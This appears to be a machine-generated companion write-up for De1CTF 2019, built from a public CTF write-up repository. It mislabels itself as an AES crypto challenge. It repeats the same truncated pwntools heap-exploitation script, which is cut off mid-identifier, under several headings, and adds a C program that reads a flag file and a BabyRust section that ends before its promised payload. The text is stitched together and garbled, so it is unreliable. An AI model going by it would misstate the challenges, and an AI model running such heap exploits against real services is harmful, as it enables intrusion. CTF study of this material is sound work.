# De1CTF CTF 2019

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F5A3DC65C6B4067B`
> Repository: balsn/ctf_writeup
> Original path: 20190803-de1ctf/README.md
> Source: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20190803-de1ctf/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `aes`
**Platform:** 20190803 De 1 CTF
**Difficulty:** 

## Description

from pwn import * r = process(["./pwn"],env={"LD_PRELOAD":"./libc.so.6"}) r = remote("{target_ip}", 8888) def create(idx,size,content): r.sendlineafter(">>","1") r.sendlineafter(":",str(size)) r.sendlineafter(":",str(idx)) r.sendafter(":",content) def rename(idx,content): r.sendlineafter(">>","3") r.sendlineafter(":",str(idx)) r.sendafter(":",content) def remove(idx): r.sendlineafter(">>","2") r.sendlineafter(":",str(idx)) create(0,0x10,p64(0)+p64(0x21)) create(1,0x10,"a") create(2,0x60,"a") create(3,0x60,"a") remove(0) remove(1) rename(1,p8(0x10)) create(0,0x10,"a") create(0,0x10,p64(0)+p64(0x91)) remove(1) create(4,0x60,"a") offset = 0x25dd#int(raw_input(":"),16) create(5,0x10,p16(offse

## Concept

from pwn import * r = process(["./pwn"],env={"LD_PRELOAD":"./libc.so.6"}) r = remote("{target_ip}", 8888) def create(idx,size,content): r.sendlineafter(">>","1") r.sendlineafter(":",str(size)) r.sendlineafter(":",str(idx)) r.sendafter(":",content) def rename(idx,content): r.sendlineafter(">>","3") r.sendlineafter(":",str(idx)) r.sendafter(":",content) def remove(idx): r.sendlineafter(">>","2") r.sendlineafter(":",str(idx)) create(0,0x10,p64(0)+p64(0x21)) create(1,0x10,"a") create(2,0x60,"a") create(3,0x60,"a") remove(0) remove(1) rename(1,p8(0x10)) create(0,0x10,"a") create(0,0x10,p64(0)+p64(0x91)) remove(1) create(4,0x60,"a") offset = 0x25dd#int(raw_input(":"),16) create(5,0x10,p16(offse

## Objective

Reproduce the documented solution for De1CTF CTF 2019 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- A+B Judge
- Weapon

## Tools

python, pwntools, strings, file, z3

## Phases

### analysis: A+B Judge

Solved in unintended way...

```c
#include 
#include 

int main()
{
int fd;
char buf[100];
fd = open("/home/ctf/flag", 0);
read(fd, buf, 100);
printf("%s\n", buf);

return 0;
}
```

### analysis: Weapon

from pwn import * r = process(["./pwn"],env={"LD_PRELOAD":"./libc.so.6"}) r = remote("{target_ip}", 8888) def create(idx,size,content): r.sendlineafter(">>","1") r.sendlineafter(":",str(size)) r.sendlineafter(":",str(idx)) r.sendafter(":",content) def rename(idx,content): r.sendlineafter(">>","3") r.sendlineafter(":",str(idx)) r.sendafter(":",content) def remove(idx): r.sendlineafter(">>","2") r.sendlineafter(":",str(idx)) create(0,0x10,p64(0)+p64(0x21)) create(1,0x10,"a") create(2,0x60,"a")

Documented artifact:
### BabyRust
We were asked to pwn a rust program. Since the program is kind of complicated, lots of stuff were done by fuzzing/trial and error.

#### Vulnerability
With some fuzzing, we quickly found that we were able to leak the heap address by using the following payload:

## Source

- Repository: `balsn/ctf_writeup`
- Path: `20190803-de1ctf/README.md`
- Commit: `f9d99dc0f446376cb8a4882d09d80a37c8fa79cf`
- URL: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20190803-de1ctf/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
